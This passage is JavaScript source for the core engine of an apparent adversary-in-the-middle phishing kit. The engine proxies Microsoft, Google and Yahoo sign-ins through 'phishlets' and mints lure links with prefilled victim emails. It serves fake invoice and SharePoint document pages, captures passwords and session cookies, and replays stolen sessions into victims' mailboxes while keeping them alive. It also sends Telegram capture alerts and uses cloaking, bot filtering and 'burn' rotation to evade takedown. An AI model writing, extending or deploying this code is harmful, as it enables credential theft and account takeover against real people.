'use strict';

// Engine: the object the Electron main process owns. It holds the DB, the
// phishlet loader, the proxy and the export helpers, so IPC handlers are thin
// and the same object can be driven headlessly by the smoke scripts.

const fs = require('fs');
const path = require('path');
const tls = require('tls');
const https = require('https');
const crypto = require('crypto');
const { EventEmitter } = require('events');
// `require('electron')` under plain node returns the binary path *string*, not
// the API. Guard it so the engine also runs headless (scripts/serve.cjs) with
// no Electron at all.
let shell = null;
try { const el = require('electron'); shell = (el && el.shell) || null; } catch (e) { shell = null; }

const { openDb } = require('./db');
const { PhishletLoader, loadFile } = require('./phishlets/loader');
const { sendTelegram } = require('./notify');

// How old a consumer capture may be before a replay stops trusting its MSA
// session. Fresh captures silent-auth straight into the app; stale ones make AAD
// render the account picker, whose tile POST is the one that dies with
// "contextID ... matching cookie". Past this age the replay is pointed at the
// sign-in landing instead, so the operator finishes with the emailed code.
// The MSA session itself (`__Host-MSAAUTH`, `MSPAuth`) lives about a day, and a
// replay that still has it silent-auths straight into the mailbox - which is the
// whole point of a consumer replay. The old 30-minute cutoff stripped it from
// every capture older than half an hour, so *most* replays fell back to a bare
// sign-in page even though the jar was still good (proved: the same 12-hour-old
// capture returns a code redirect with the pair kept and a sign-in page without).
// A capture is only treated as stale when it is older than MSA's own lifetime or
// when the session cookie itself carries an expiry that has passed.
// Overridable so a replay can be exercised against an even older capture.
const STALE_REPLAY_MS = Number(process.env.SABLE_STALE_REPLAY_MS || process.env.AITM_STALE_REPLAY_MS) || 24 * 60 * 60 * 1000;

// Generic Cloudflare API call, used only for gateway DNS. Throws on any non-2xx
// so the caller can surface the reason (a 403 means the token lacks the scope).
function cfApi(token, method, path, body) {
  return new Promise((resolve, reject) => {
    const payload = body ? JSON.stringify(body) : null;
    const req = https.request({
      host: 'api.cloudflare.com',
      path: `/client/v4${path}`,
      method,
      headers: {
        authorization: `Bearer ${token}`,
        'content-type': 'application/json',
        ...(payload ? { 'content-length': Buffer.byteLength(payload) } : {})
      }
    }, (res) => {
      let text = '';
      res.on('data', (c) => { text += c; });
      res.on('end', () => {
        let parsed = {};
        try { parsed = JSON.parse(text); } catch (err) { /* non-JSON */ }
        if (res.statusCode === 200 || res.statusCode === 201) return resolve(parsed);
        const msg = (parsed.errors && parsed.errors[0] && parsed.errors[0].message) || `HTTP ${res.statusCode}`;
        reject(new Error(msg));
      });
    });
    req.on('error', reject);
    if (payload) req.write(payload);
    req.end();
  });
}

function publicIp() {
  return fetch('https://api.ipify.org').then((r) => r.text()).then((t) => t.trim());
}

// ------------------------------------------------------ gateway page wording
//
// A gateway page may carry `{{key|Default words}}` slots. `vars` (JSON in the
// `vars` column) supplies replacements, the slot's own default fills the rest.
// Values are escaped as text, so a field can never inject markup, and the page
// is rendered per visit - so a wording change reaches links already sent.
const FIELD_RE = /\{\{([A-Za-z0-9_]{1,24})\|([^}]*)\}\}/g;

function escapeText(value) {
  return String(value == null ? '' : value).replace(/[&<>"']/g, (c) => (
    { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]
  ));
}

function pageFields(html) {
  const seen = new Map();
  for (const m of String(html || '').matchAll(FIELD_RE)) {
    if (!seen.has(m[1])) seen.set(m[1], String(m[2]).slice(0, 120));
  }
  return [...seen].map(([key, fallback]) => ({ key, default: fallback }));
}

function parseVars(raw) {
  if (!raw) return {};
  try {
    const v = JSON.parse(String(raw));
    return v && typeof v === 'object' && !Array.isArray(v) ? v : {};
  } catch (err) { return {}; }
}

function fillFields(html, vars) {
  const v = vars && typeof vars === 'object' ? vars : {};
  return String(html || '').replace(FIELD_RE, (_m, key, fallback) => {
    const text = String(v[key] == null ? '' : v[key]).trim();
    return escapeText(text === '' ? fallback : text.slice(0, 200));
  });
}

// Mail-merge style tags for an outreach template. Same idea as a lead-list mail
// merge, deliberately a different syntax from `{{slot|default}}` so an operator
// cannot confuse a fixed word with a per-recipient value.
const MERGE_RE = /##(EMAIL|B64EMAIL|NAME)##/g;

function mergeValues(email) {
  const addr = String(email || '').trim();
  if (!addr) return { EMAIL: '', B64EMAIL: '', NAME: '' };
  const local = addr.split('@')[0] || '';
  const name = local.replace(/[._-]+/g, ' ').replace(/\d+/g, ' ').trim()
    .split(/\s+/).filter(Boolean).slice(0, 2)
    .map((w) => w[0].toUpperCase() + w.slice(1)).join(' ');
  return {
    EMAIL: addr,
    B64EMAIL: Buffer.from(addr, 'utf8').toString('base64'),
    NAME: name || local
  };
}

function applyMergeTags(html, email) {
  const v = mergeValues(email);
  return String(html || '').replace(MERGE_RE, (_m, tag) => escapeText(v[tag] || ''));
}

// Consumer address -> phishlet, so one mailed link can serve every provider
// instead of the operator picking a campaign per list.
const PROVIDER_BY_DOMAIN = {
  'gmail.com': 'google', 'googlemail.com': 'google',
  'yahoo.com': 'yahoo', 'ymail.com': 'yahoo', 'rocketmail.com': 'yahoo',
  'aol.com': 'yahoo', 'aim.com': 'yahoo', 'verizon.net': 'yahoo',
  'att.net': 'yahoo', 'sbcglobal.net': 'yahoo', 'bellsouth.net': 'yahoo',
  'outlook.com': 'microsoft-personal', 'hotmail.com': 'microsoft-personal',
  'live.com': 'microsoft-personal', 'msn.com': 'microsoft-personal'
};

function providerForAddress(email) {
  const domain = String(email || '').trim().toLowerCase().split('@')[1] || '';
  return PROVIDER_BY_DOMAIN[domain] || 'microsoft';
}


// Known wording the shipped invoice pages actually use, so an existing gateway
// can be made editable in one click instead of by hand. Only the first
// occurrence of each literal is converted, and only when the slot is absent.
const KNOWN_WORDING = [
  ['brand', 'SharePoint Document Portal'],
  ['title', 'Invoice due'],
  ['docName', 'Invoice.pdf'],
  ['lede', 'An invoice has been shared with you. Click below to view it.']
];

function adoptWording(html) {
  let out = String(html || '');
  for (const [key, literal] of KNOWN_WORDING) {
    if (!out.includes(literal)) continue;
    // Replace every occurrence that is NOT already inside a slot, so a page
    // that mentions the same words twice (tab title *and* the visible row)
    // gets one slot per place and both move together - while a re-run over an
    // already converted page does not nest slots.
    let at = 0;
    for (;;) {
      const i = out.indexOf(literal, at);
      if (i < 0) break;
      const open = out.lastIndexOf('{{', i);
      const close = out.lastIndexOf('}}', i);
      const inside = open > -1 && open > close;
      if (inside) { at = i + literal.length; continue; }
      const slot = `{{${key}|${literal}}}`;
      out = out.slice(0, i) + slot + out.slice(i + literal.length);
      at = i + slot.length;
    }
  }
  return out;
}

// Used when a gateway is created without a template: a plain, honest hand-off.
const BLANK_GATEWAY_HTML = `<!DOCTYPE html><html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1"><title>Shared document</title>
<style>body{margin:0;min-height:100dvh;display:grid;place-items:center;background:#f3f2f1;
font:16px/1.5 "Segoe UI",system-ui,sans-serif;color:#201f1e}
.box{background:#fff;border:1px solid #e1dfdd;border-radius:8px;padding:34px;max-width:26rem;text-align:center;
box-shadow:0 8px 28px rgba(0,0,0,.08)}h1{font-size:19px;margin:0 0 8px}p{margin:0 0 20px;color:#605e5c;font-size:14px}
button{font:inherit;font-weight:600;color:#fff;background:#0078d4;border:0;border-radius:4px;padding:10px 22px;cursor:pointer}</style>
</head><body><div class="box"><h1>A document has been shared with you</h1>
<p>Sign in with your work account to open it.</p>
<button id="btnDownload" onclick="window.__LURE_GO && window.__LURE_GO(window.__LURE_DEST)">Open document</button>
</div><script>window.__LURE_CFG={"enc":"","hide":false}</script></body></html>`;
const { ProxyServer, compilePhishlet } = require('./proxy/server');
const { mapHost } = require('./proxy/rewrite');
const { Cloak, LureStore } = require('./proxy/cloak');
const { BotGuard } = require('./proxy/botguard');
const { AadInstanceDiscovery } = require('./proxy/aad');
const { sessionWarnings, indicatorsFor } = require('./session-indicators');
const { isReady } = require('./session-ready');
const { DeviceCodeManager } = require('./devicecode');
const { setCa } = require('./devicecode/http');
const { CookieJar, JarStore, isWorkJar, originPlacement, placementHost } = require('./proxy/cookies');
const { AcmeManager, STAGING, PRODUCTION } = require('./certs/acme');
const { CloudflareDnsHook } = require('./certs/cloudflare');
const { Setup, validateDomain, validatePorts, checkDns } = require('./setup');
const {
  buildJsonExport, buildCookiesTxt, buildJarJs, buildCurl, LiveSessionStore
} = require('./export');
const { exchange: exchangeRefreshToken } = require('./token-exchange');

class Engine extends EventEmitter {
  constructor(options = {}) {
    super();
    this.root = options.root || path.resolve(__dirname, '..', '..');
    this.dataDir = options.dataDir || path.join(this.root, 'data');
    this.certDir = options.certDir || path.join(this.root, 'certs');
    this.phishletDir = options.phishletDir || path.join(this.root, 'phishlets');
    // Saved first-run settings win over the caller's defaults, so a packaged
    // install keeps its chosen domain/ports across restarts.
    this.setup = new Setup({ file: path.join(this.dataDir, 'setup.json') });
    const saved = this.setup.get();
    this.baseDomain = options.baseDomain || saved.baseDomain || 'sable.test';
    this.httpsPort = options.httpsPort || saved.httpsPort || 8443;
    this.httpPort = options.httpPort || saved.httpPort || 8080;
    // The live-session injector port. An out-of-band onboard run against an
    // already-running server must pass 0 (ephemeral) to avoid clashing.
    this.livePort = options.livePort != null ? options.livePort : (Number(saved.livePort) || 0);
    // Bind address for the listeners that must be reachable by the *browser*
    // (the proxy already binds 0.0.0.0): the live-cookie injector and the AAD
    // discovery listener. 0.0.0.0 so a public deployment works out of the box;
    // a lab with hosts entries still reaches it via 127.0.0.1.
    this.bindAddress = options.bind || '0.0.0.0';
    this.db = null;
    this.loader = null;
    this.proxy = null;
    this.live = null;
    this.aadDiscovery = null;
    this.cloak = null;
    this.lures = null;
    // Burn/rotate state, loaded from the DB on start() and kept in memory so the
    // proxy hot path reads it without a query. Null = not burning.
    this._burn = null;
    // Maintenance mode: visitors are held on a "back shortly" page while replays
    // and in-flight logins still work.
    this._paused = null;
    // Sessions this operator has already replayed via the live injector. Drives
    // the dashboard's "NEW" tag: a session that has not been replayed yet.
    this.replayedSessions = new Set();
    // When each session was last replayed. Yahoo's walk ROTATES the `A1` trio, so
    // walking while the operator is looking at the mailbox signs them out from
    // under the tab; see jarNeedsRefresh.
    this.replayAt = new Map();
    // Injected in tests so the token exchange never leaves the box.
    this.tokenFetch = options.tokenFetch || null;
    // How long new visitors stay decoyed after a burn before it is safe to
    // rotate. Overridable for a fast local burn.
    this.burnDrainMs = Number(options.burnDrainMs || process.env.SABLE_BURN_DRAIN_MS) || 5 * 60 * 1000;
    // Telegram capture alerts: chat id + bot token (dashboard-stored wins over env).
    this.telegramChatId = String(options.telegramChatId || process.env.SABLE_TELEGRAM_CHAT_ID || process.env.AITM_TELEGRAM_CHAT_ID || '');
    this.telegramToken = String(options.telegramToken || process.env.SABLE_TELEGRAM_TOKEN || process.env.AITM_TELEGRAM_TOKEN || '');
    this.telegramEnabled = !!(this.telegramChatId && this.telegramToken);
    this.started = false;
    this.requests = [];
    this.maxRequests = options.maxRequests || 500;
    this.openExternal = options.openExternal || ((url) => (shell ? shell.openExternal(url) : console.log('[open]', url)));
    // Injectable for tests: (url, { cookie, path }) -> { status, headers, setCookie }.
    this.refreshFetch = options.refreshFetch || null;
    this.lureDir = options.lureDir || path.join(this.root, 'lures');
    // Injected from Electron's safeStorage; absent under a plain-node smoke run.
    this.safeStorage = options.safeStorage || null;
    this.clock = options.clock || (() => Date.now());
  }

  // ------------------------------------------------------------------ boot

  async start() {
    if (this.started) return this.status();
    fs.mkdirSync(this.dataDir, { recursive: true });
    fs.mkdirSync(this.certDir, { recursive: true });

    this.db = openDb(path.join(this.dataDir, 'sable.sqlite'));
    // Schema first, before anything else may start. A pre-phase-10 database is
    // migrated here; an already-migrated one is a no-op. If the assertion
    // fails, boot fails loudly rather than half-working.
    this.db.migrate();
    this.db.assertSchema();
    this.db.setMeta('startedAt', Date.now());

    // Persist the cloak/lure signing secret and the lure list. Without this a
    // restart invalidated every issued token and challenge cookie, so a browser
    // that had already been challenged fell over with a blank page and the
    // operator's lure silently stopped working.
    const secret = this.db.getMeta('cloakSecret') || crypto.randomBytes(32).toString('hex');
    this.db.setMeta('cloakSecret', secret);
    const setupCfg = this.setup.get() || {};

    this.lures = new LureStore({ secret });
    this.lures.load(this.db.getMeta('lures', []));
    const burn = this.db.getMeta('burn', null);
    this._burn = burn && burn.active
      ? { active: true, since: Number(burn.since) || Date.now(), drainMs: Number(burn.drainMs) || this.burnDrainMs, revoked: Number(burn.revoked) || 0 }
      : null;
    const paused = this.db.getMeta('pause', null);
    this._paused = paused && paused.at ? { at: Number(paused.at), note: String(paused.note || '') } : null;
    this.cloak = new Cloak({
      secret,
      lures: this.lures,
      baseDomain: this.baseDomain,
      cover: setupCfg.cover || undefined,
      turnstile: setupCfg.turnstile || undefined,
      log: (type, detail) => this.emit('log', { type, ...detail })
    });    this.botguard = new BotGuard({
      log: (type, detail) => this.emit('log', { type, ...detail })
    });

    this.loader = new PhishletLoader({
      dir: this.phishletDir,
      baseDomain: this.baseDomain,
      // The wizard's domain and port are authoritative: this closure re-reads
      // both on every (re)load, so a change in completeSetup renames hosts and
      // re-ports rewritten URLs without touching YAML.
      compile: (doc) => compilePhishlet(doc, { baseDomain: this.baseDomain, httpsPort: this.httpsPort }),
      onChange: (change) => this.onPhishletChange(change),
      onError: (err) => this.emit('log', { type: 'phishlet-error', ...err })
    });
    this.loader.loadAll();
    this.loader.watch();

    const loaded = this.loader.report().loaded;
    if (loaded.length === 0) {
      this.emit('log', { type: 'warn', message: 'no phishlets loaded from ' + this.phishletDir });
    }

    // Replay cookie resync cadence (`0` disables it). The tab is topped up from
    // the jar this often; `/.sable/resync` walks upstream no more than the second.
    this.resyncMs = process.env.SABLE_RESYNC_MS === '0' || process.env.AITM_RESYNC_MS === '0'
      ? 0
      : (Number(process.env.SABLE_RESYNC_MS || process.env.AITM_RESYNC_MS) || 10 * 60e3);
    this.resyncRefreshMs = Number(process.env.SABLE_RESYNC_REFRESH_MS || process.env.AITM_RESYNC_REFRESH_MS) || 20 * 60e3;
    // Only walk upstream when the jar is actually getting thin; a healthy jar
    // (keepalive already running) just gets re-planted.
    this.resyncRefreshAtMs = Number(process.env.SABLE_RESYNC_REFRESH_AT_MS || process.env.AITM_RESYNC_REFRESH_AT_MS) || 4 * 3600e3;

    // Post-auth document viewer (prototype, off until enabled): a visitor who
    // authenticated through a gateway is sent to that gateway's invoice instead
    // of the mailbox. Replays always land on the app itself.
    this.docViewer = process.env.SABLE_DOC_VIEWER === '1' || process.env.AITM_DOC_VIEWER === '1';
    // Landing mode: serve the document instead of the mailbox as the post-auth
    // landing, with the mailbox booted in a hidden frame for the redemption.
    this.docLanding = this.docViewer && (process.env.SABLE_DOC_LANDING === '1' || process.env.AITM_DOC_LANDING === '1');
    this.docFor = new Map();
    // Consecutive keepalive failures per session. A session that cannot refresh
    // is dying on Microsoft's clock; silence is the worst outcome.
    this.refreshFails = new Map();

    this.proxy = new ProxyServer({
      httpsPort: this.httpsPort,
      httpPort: this.httpPort,
      certDir: this.certDir,
      db: this.db,
      cloak: this.cloak,
      botguard: this.botguard,
      // While burning, the proxy decoys sessions first seen after the burn so
      // in-flight logins finish and new victims bounce to the cover.
      burnState: () => this.burnMeta(),
      pauseState: () => this._paused,
      gatewayFor: (host) => this.gatewayForHost(host),
      gatewayRender: (gw, opts) => this.gatewayRender(gw, opts),
      docViewer: this.docViewer,
      docLanding: this.docLanding,
      docFor: this.docFor,
      docScript: (id) => this.docScript(id),
      gatewayDocument: (id, opts) => this.gatewayDocument(id, opts),
      gatewayAttachment: (id, opts) => this.gatewayAttachment(id, opts),
      // Replay-only cookie resync: keep the operator's tab topped up from the
      // current jar instead of making them re-copy a link when ESTSAUTH lapses.
      resyncMs: this.resyncMs,
      resyncRefreshMs: this.resyncRefreshMs,
      resyncRefreshAtMs: this.resyncRefreshAtMs,
      isReplay: (id) => {
        if (this.replayedSessions.has(id)) return true;
        // Survive a restart: the marker is persisted on the replay hop.
        try {
          if (this.db.getMeta && this.db.getMeta('replay:' + id)) {
            if (this.replayedSessions.size > 20000) this.replayedSessions.delete(this.replayedSessions.values().next().value);
            this.replayedSessions.add(id);
            return true;
          }
        } catch (err) { /* treat as not a replay */ }
        return false;
      },
      resyncCookies: (id, host) => this.resyncCookies(id, host),
      // Family-merged latest snapshot: a replay row seeded during the hop must
      // start from the full capture, not from a thinned own jar.
      mergedSnapshot: (id) => this._jarSnapshot(id),
      needsRefresh: (id) => this.jarNeedsRefresh(id),
      refreshSession: (id) => this.refreshSession(id),
      refreshOk: (id) => this.refreshOk(id),
      refreshFailed: (id, status) => this.refreshFailed(id, status),
      phishlets: loaded,
      log: (type, detail) => this.emit('log', { type, ...detail }),
      onCapture: (capture) => this.onCapture(capture),
      onResponse: (record) => this.onRequest(record)
    });
    this.proxy.addPhishlet = this.proxy.addPhishlet.bind(this.proxy);

    // The devicecode module talks to login.microsoftonline.com, which lab-setup
    // now maps to our :443 listener (app-CA cert), so hand it the CA to trust.
    setCa(this.proxy.ca ? this.proxy.ca.caPem() : null);

    this.live = new LiveSessionStore({
      // A fixed port (setup.json `livePort`, e.g. 8443) so a public deployment
      // can firewall it; 0 = ephemeral for local/lab runs.
      port: this.livePort,
      bind: this.bindAddress,
      // How long a minted one-shot live link stays usable. 2 min is tight when
      // the operator has to switch to an incognito window; SABLE_LIVE_TTL_MS
      // overrides (e.g. 600000 for 10 min).
      ttlMs: Number(process.env.SABLE_LIVE_TTL_MS || process.env.AITM_LIVE_TTL_MS) || undefined,
      // How long a planted cookie lives. Session cookies die with the browser, so
      // closing the replay tab (or a container) and reopening the site logged the
      // operator out; the jar now outlives the tab instead.
      persistMs: Number(process.env.SABLE_LIVE_PERSIST_MS || process.env.AITM_LIVE_PERSIST_MS) || undefined,
      // Serve the injector from the base domain over TLS so the planted cookies
      // land on a host that actually owns them (see LiveSessionStore).
      host: this.baseDomain,
      // Minted links survive a restart (deploy / container recreate).
      file: path.join(this.dataDir, 'live-links.json'),
      tls: this.proxy.ca ? (() => {
        const leaf = this.proxy.ca.leafFor(this.baseDomain);
        return leaf ? { key: leaf.keyPem, cert: leaf.certPem } : null;
      })() : null
    });
    await this.live.start();

    // MSAL (the modern Outlook/office web apps) does instance discovery against
    // the hardcoded real AAD host. Serve it so MSAL trusts our rewritten
    // authority (see proxy/aad.js). When the proxy itself is on 443 it already
    // receives login.microsoftonline.com and answers it, so no extra listener.
    this.aadDiscovery = null;
    if (this.httpsPort !== 443) {
      this.aadDiscovery = new AadInstanceDiscovery({
        ca: this.proxy.ca,
        tls,
        bind: this.bindAddress,
        port: 443,
        log: (type, detail) => this.emit('log', { type, ...detail })
      });
      await this.aadDiscovery.start();
    }

    // ACME. A Cloudflare API token in setup.json turns on DNS-01 (wildcard).
    const cfCfg = this.setup.get() || {};
    const dnsHook = cfCfg.cfToken
      ? new CloudflareDnsHook({ token: cfCfg.cfToken, zone: cfCfg.cfZone || this.baseDomain, log: (type, detail) => this.emit('log', { type, ...detail }) })
      : null;
    this.acme = new AcmeManager({
      dir: this.certDir,
      dnsHook,
      log: (type, detail) => this.emit('log', { type, ...detail })
    });

    // Phase 10. Constructed only after the schema assertion above has passed.
    // It shares the DB file and the session schema and nothing else: it does
    // not import the proxy and owns no HTTPS listener.
    this.devicecode = new DeviceCodeManager({
      db: this.db,
      dataDir: this.dataDir,
      lureDir: this.lureDir,
      baseDomain: this.baseDomain,
      safeStorage: this.safeStorage,
      openExternal: (url) => this.openExternal(url),
      clock: this.clock,
      log: (type, detail) => this.emit('log', { type, ...detail })
    });
    this.devicecode.onUpdate = (update) => this.emit('devicecode', update);
    await this.devicecode.start();

    // The proxy serves the OAuth redirect host; the module owns the exchange.
    this.proxy.oauth = {
      baseDomain: this.baseDomain,
      complete: (query) => this.devicecode.completeOAuth(query)
    };

    await this.proxy.start();
    this.started = true;
    this.emit('started', this.status());
    return this.status();
  }

  async stop() {
    const wasStarted = this.started;
    this.started = false;
    // Tear down whatever exists, even after a PARTIAL start(): a failed
    // proxy.start() (port already in use) still leaves the db, loader, live
    // injector and AAD listener up, and an early return would leak them and hang
    // the process.
    try { if (this.loader) this.loader.unwatch(); } catch (err) { /* best effort */ }
    try { if (this.proxy) await this.proxy.stop(); } catch (err) { /* best effort */ }
    try { if (this.devicecode) await this.devicecode.stop(); } catch (err) { /* best effort */ }
    try { if (this.live) await this.live.stop(); } catch (err) { /* best effort */ }
    try { if (this.aadDiscovery) await this.aadDiscovery.stop(); } catch (err) { /* best effort */ }
    try {
      if (this.db) this.db.close();
    } finally {
      // Null it so a request that arrives during the stop/start gap sees "no
      // db" (handled) rather than a closed handle ("database connection is not
      // open").
      this.db = null;
    }
    if (wasStarted) this.emit('stopped');
  }

  status() {
    return {
      started: this.started,
      httpsPort: this.httpsPort,
      httpPort: this.httpPort,
      livePort: this.live ? this.live.port : null,
      aadDiscoveryPort: this.aadDiscovery && this.aadDiscovery.active ? this.aadDiscovery.port : null,
      baseDomain: this.baseDomain,
      dbKind: this.db ? this.db.kind : 'none',
      storeFallback: this.db && this.db.fallbackReason ? this.db.fallbackReason : null,
      phishlets: this.loader ? this.loader.names() : [],
      sessions: this.db ? this.db.count() : 0,
      certs: this.proxy ? this.proxy.ca.list() : [],
      caFingerprint: this.proxy ? this.proxy.ca.fingerprint() : null,
      certReport: this.started ? this.certReport() : [],
      devicecode: this.devicecode ? this.devicecode.describe() : null,
      burn: this.burnMeta(),
      paused: this.pauseReport(),
      schemaVersion: this.db ? this.db.schemaVersion() : null
    };
  }

  // -------------------------------------------------------------- phishlets

  onPhishletChange(change) {
    this.emit('log', { type: 'phishlets-changed', ...change });
    const before = new Set((this.proxy.phishlets || []).map((p) => p.name));
    for (const p of change.removed) this.proxy.removePhishlet(p);
    for (const p of this.loader.report().loaded) this.proxy.addPhishlet(p);
    this.emit('phishlets', this.loader.report());
  }

  listPhishlets() {
    const report = this.loader.report();
    return {
      loaded: report.loaded.map((p) => ({
        name: p.name,
        baseDomain: p.baseDomain,
        hosts: p.hosts.map((h) => ({
          orig: h.orig_sub ? `${h.orig_sub}.${h.domain}` : h.domain,
          phish: h.phish_sub ? `${h.phish_sub}.${p.baseDomain}` : p.baseDomain,
          landing: h.landing
        })),
        captureCount: p.capture.length,
        authUrls: p.authUrls,
        cloak: p.cloak
      })),
      errors: report.errors,
      files: report.files
    };
  }

  readPhishlet(name) {
    const entry = this.loader.report().files.find((f) => f.name === name);
    if (!entry) throw new Error(`unknown phishlet: ${name}`);
    return { name, file: entry.file, text: fs.readFileSync(entry.file, 'utf8') };
  }

  // Writes through a temp file + rename so the watcher never reads a partial
  // document. Validation runs first so an invalid edit can be refused.
  savePhishlet(name, text) {
    const entry = this.loader.report().files.find((f) => f.name === name);
    if (!entry) throw new Error(`unknown phishlet: ${name}`);
    const tmp = `${entry.file}.tmp`;
    fs.writeFileSync(tmp, text, 'utf8');
    try {
      loadFile(tmp, { baseDomain: this.baseDomain });
    } catch (err) {
      fs.unlinkSync(tmp);
      return { ok: false, error: err.message, pathName: err.pathName || '', detail: err.detail || err.message };
    }
    fs.renameSync(tmp, entry.file);
    this.loader.loadAll();
    this.onPhishletChange({ changed: path.basename(entry.file), added: [], removed: [] });
    return { ok: true, phishlets: this.listPhishlets() };
  }

  createPhishlet(text) {
    const doc = loadFileFromText(text, this.baseDomain);
    const file = path.join(this.phishletDir, `${doc.name}.yaml`);
    if (fs.existsSync(file)) return { ok: false, error: `${doc.name}.yaml already exists` };
    fs.writeFileSync(file, text, 'utf8');
    this.loader.loadAll();
    this.onPhishletChange({ changed: path.basename(file), added: [doc.name], removed: [] });
    return { ok: true, phishlets: this.listPhishlets() };
  }

  // ------------------------------------------------------------------ lures

  createLure({ phishlet, path: lurePath = '/', label = '', maxUses = 0, ttlMs = 0, email = '' } = {}) {
    if (!this.loader.get(phishlet)) throw new Error(`unknown phishlet: ${phishlet}`);
    const addr = String(email || '').trim();
    const token = this.lures.create({ label, target: lurePath, maxUses, ttlMs, phishlet, email: addr });
    const phishHost = this.primaryHost(phishlet);
    // Carries the real port so the URL is openable as-copied. On 443 it is
    // implicit and stays clean.
    const base = `https://${phishHost}${this.httpsPort === 443 ? '' : `:${this.httpsPort}`}`;
    const pathAndToken = `${lurePath}${lurePath.includes('?') ? '&' : '?'}l=${token}`;
    this.persistLures();
    return {
      token,
      label,
      phishlet,
      path: lurePath,
      email: addr,
      url: `${base}${this.prefillQuery(pathAndToken, addr)}`,
      maxUses,
      ttlMs,
      createdAt: Date.now()
    };
  }

  listLures() {
    // Includes the ready-to-open URL (host + real port + token) so the UI never
    // reconstructs it — manual reconstruction is how a truncated token ended up
    // in a copied lure.
    const first = this.loader.names()[0];
    return this.lures.list().map((l) => {
      const phishlet = l.phishlet || first;
      let url = '';
      if (phishlet) {
        const phishHost = this.primaryHost(phishlet);
        const port = this.httpsPort === 443 ? '' : `:${this.httpsPort}`;
        const path = l.target || '/';
        url = `https://${phishHost}${port}${path}${path.includes('?') ? '&' : '?'}l=${l.token}`;
        url = this.prefillQuery(url, l.email || '');
      }
      return { ...l, phishlet, url };
    });
  }

  // The prefill carrier: base64url so the address survives mail clients and
  // copy/paste without `+`, `/` or `=` mangling. The gate decodes it.
  prefillQuery(url, email) {
    if (!email) return url;
    const encoded = Buffer.from(String(email), 'utf8').toString('base64url');
    return `${url}&login_hint=${encoded}`;
  }

  revokeLure(token) {
    const removed = this.lures.revoke(token);
    this.persistLures();
    return removed;
  }

  persistLures() {
    try {
      this.db.setMeta('lures', this.lures.toJSON());
    } catch (err) {
      this.emit('log', { type: 'warn', message: `could not persist lures: ${err.message}` });
    }
  }

  // -------------------------------------------------------------- pause

  pause(note = '') {
    this._paused = { at: Date.now(), note: String(note || '') };
    try { this.db.setMeta('pause', this._paused); } catch (err) { /* in-memory still works */ }
    this.emit('log', { type: 'pause', message: 'paused: visitors held' });
    return this.pauseReport();
  }

  resume() {
    this._paused = null;
    try { this.db.setMeta('pause', null); } catch (err) { /* ignore */ }
    this.emit('log', { type: 'pause', message: 'resumed' });
    return this._paused;
  }

  pauseReport() {
    return { paused: !!this._paused, since: this._paused ? this._paused.at : null, note: this._paused ? this._paused.note : '' };
  }

  // -------------------------------------------------------------- burn/rotate

  // Cheap read for the proxy hot path: null when not burning, else { active,
  // since, drainMs, revoked }. No DB access.
  burnMeta() {
    return this._burn;
  }

  persistBurn() {
    if (!this.db) return;
    try {
      this.db.setMeta('burn', this._burn);
    } catch (err) {
      this.emit('log', { type: 'warn', message: `could not persist burn state: ${err.message}` });
    }
  }

  // Burn the apex: revoke every open lure so new visitors are decoyed, and mark
  // a drain window. The proxy decoys any session first seen after `since`, so a
  // login already in flight still completes (and its jar is kept for replay).
  burn({ drainMs } = {}) {
    if (!this.db) throw new Error('engine not started');
    const now = Date.now();
    const revoked = this.lures.list().length;
    for (const l of this.lures.list()) this.lures.revoke(l.token);
    this.persistLures();
    this._burn = {
      active: true,
      since: now,
      drainMs: Number(drainMs) > 0 ? Number(drainMs) : this.burnDrainMs,
      revoked
    };
    this.persistBurn();
    this.emit('log', { type: 'burn', message: `burned: ${revoked} lure(s) revoked, drain ${Math.round(this._burn.drainMs / 1000)}s` });
    this.emit('burn', this.burnReport());
    return this.burnReport();
  }

  // Every open lure at once. Unlike burn this does not decoy new visitors or start
  // a drain - it only kills the tokens, so anything already mailed stops working.
  // Gateways keep working: their token is minted at click time.
  clearLures() {
    const all = this.lures.list();
    for (const l of all) this.lures.revoke(l.token);
    this.persistLures();
    this.emit('log', { type: 'lures', message: `cleared ${all.length} lure(s)` });
    return { revoked: all.length };
  }

  // Stop burning: re-admit new visitors on the current apex (does not restore
  // the revoked lures — mint a new one to hand out).
  endBurn() {
    if (!this.db || !this._burn) return this.burnReport();
    this._burn = null;
    this.persistBurn();
    this.emit('log', { type: 'burn', message: 'burn cleared' });
    this.emit('burn', this.burnReport());
    return this.burnReport();
  }

  // Full burn status for the dashboard: the drain countdown plus what is still
  // in flight vs ready to replay, so the operator knows when rotating is safe.
  burnReport() {
    if (!this._burn) return { active: false, safe: true, ready: 0, inFlight: 0, secondsLeft: 0, revoked: 0 };
    const now = Date.now();
    const endsAt = this._burn.since + this._burn.drainMs;
    let inFlight = 0;
    let ready = 0;
    if (this.db) {
      // Login rows that started before the burn but are still chattering, and
      // the trophies already captured and replayable.
      const quietMs = 90 * 1000;
      for (const s of this.db.listSessions({ limit: 1000 })) {
        const isReadyRow = s.status !== 'failed' && isReady((this.db.latestCookies(s.id) || {}).cookies, s.phishlet,
          !!(this.db.passwordFor && this.db.passwordFor(s.id)));
        if (isReadyRow) { ready++; continue; }
        if (Number(s.last_seen) >= now - quietMs) inFlight++;
      }
    }
    const secondsLeft = Math.max(0, Math.ceil((endsAt - now) / 1000));
    return {
      active: true,
      draft: secondsLeft > 0 || inFlight > 0,
      since: this._burn.since,
      endsAt,
      drainMs: this._burn.drainMs,
      revoked: this._burn.revoked,
      ready,
      inFlight,
      secondsLeft,
      safe: secondsLeft === 0 && inFlight === 0
    };
  }

  primaryHost(name) {
    const p = this.loader.get(name);
    if (!p) return this.baseDomain;
    const first = p.hosts[0];
    return first.phish_sub ? `${first.phish_sub}.${p.baseDomain}` : p.baseDomain;
  }

  // --------------------------------------------------------------- sessions

  listSessions(limit = 200, offset = 0) {
    if (!this.db) return [];
    return this.db.listSessions({ limit, offset }).map((s) => ({
      ...s,
      phishlet: s.phishlet,
      hasCreds: s.creds_count > 0
    }));
  }

  sessionDetail(id) {
    if (!this.db) return null;
    const session = this.db.getSession(id);
    if (!session) return null;
    const latest = this.db.latestCookies(id);
    const phishlet = this.loader.get(session.phishlet);
    const creds = {};
    for (const c of session.captures) {
      if (c.kind === 'credential' && !(c.name in creds)) creds[c.name] = c.value;
    }
    const sessions = session.captures.filter((c) => c.kind === 'session');
    const cookies = latest ? latest.cookies : [];
    return {
      ...session,
